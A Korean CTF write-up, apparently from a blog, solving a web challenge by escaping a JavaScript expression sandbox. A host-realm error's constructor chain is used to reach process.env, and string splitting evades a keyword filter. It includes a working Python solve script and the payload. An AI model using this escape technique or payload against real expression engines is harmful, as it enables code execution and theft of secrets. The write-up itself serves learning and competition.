---
{"title":"Workflow Forge","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","web"],"summary":"N0v4 CTF 2026 web 문제 풀이."}
---

# Workflow Forge

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 요약

워크플로의 `{{ ... }}` 식은 격리된 JavaScript 환경에서 실행된다. 하지만 제공된 `helpers.formatValue`가 만든 오류 객체는 격리 환경 바깥의 객체였다. 그 오류의 생성자로 바깥쪽 JavaScript 함수를 만들어 환경 변수 `FLAG`를 읽었다.

## 풀이 원리

사용자는 워크플로 식을 작성하고 `/workflow/<id>/preview`에 보낼 수 있다. 실제로 `{{ 7*7 }}`을 보내면 `{"ok":true,"result":49}`가 돌아왔다. `process` 같은 Node.js 내부 객체를 식에 직접 적으면 `Expression could not be evaluated.`로 거절됐다.

그런데 식에는 `helpers.formatValue`라는 함수가 제공된다. `Object.create(null)`은 기본 문자열 변환 방법이 없는 객체다. 이 객체를 `formatValue`에 넘기면 문자열 변환 중 `TypeError`가 발생한다. 식 안의 `try/catch`로 그 오류를 잡아 비교했을 때, `Object.getPrototypeOf(e) === Object.getPrototypeOf(new TypeError())`는 `false`였다. 즉, 잡힌 오류는 식의 격리 환경과 다른 쪽에서 만들어졌다.

JavaScript에서 오류의 `constructor`는 그 오류를 만든 함수이고, 그 함수의 `constructor`는 새 함수를 만드는 `Function`이다. 바깥쪽 오류에서 이 경로를 따라가면 바깥쪽 권한을 가진 함수가 생긴다. 입력 필터가 `process`와 `constructor`를 직접 쓰는 것을 막으므로, 식에서는 `'con'+'structor'`, `'pro'+'cess'`처럼 조각을 합쳤다. 같은 방식으로 `process.env['FL'+'AG']`를 읽었다.

## 풀이 코드

### solve.py

```python
import re
import secrets
import requests

base = "https://installations-characterized-economies-copyrighted.trycloudflare.com"
s = requests.Session()
username = "solver_" + secrets.token_hex(6)
password = secrets.token_urlsafe(18)

# 이 서비스에서 새 작업 계정을 만들고 워크플로를 생성한다.
r = s.post(base + "/register", data={"username": username, "password": password}, timeout=15)
r.raise_for_status()
r = s.post(base + "/workflow/new", data={"name": "Probe", "expression": "{{ 7*7 }}"}, timeout=15)
r.raise_for_status()
match = re.search(r"/workflow/(\d+)/edit", r.url)
if not match:
    raise RuntimeError("워크플로 생성 실패")
workflow_id = match.group(1)

payload = (
    "{{ (()=>{try{helpers.formatValue(Object.create(null))}"
    "catch(e){let p=e['con'+'structor']['con'+'structor']"
    "('return pro'+'cess')();return p.env['FL'+'AG']}})() }}"
)
r = s.post(
    base + f"/workflow/{workflow_id}/preview",
    json={"expression": payload, "context": {"item": {"name": "Notebook", "price": 42}}},
    timeout=15,
)
r.raise_for_status()
data = r.json()
if not data.get("ok"):
    raise RuntimeError(data)
print(data["result"])
```

## 결과

미리보기 응답: `{"ok":true,"result":"NVR{3xpr3ss10n_3sc4p3d_th3_b0x}"}`. 플랫폼 제출 결과: `correct: true`.

## 플래그

```text
NVR{3xpr3ss10n_3sc4p3d_th3_b0x}
```
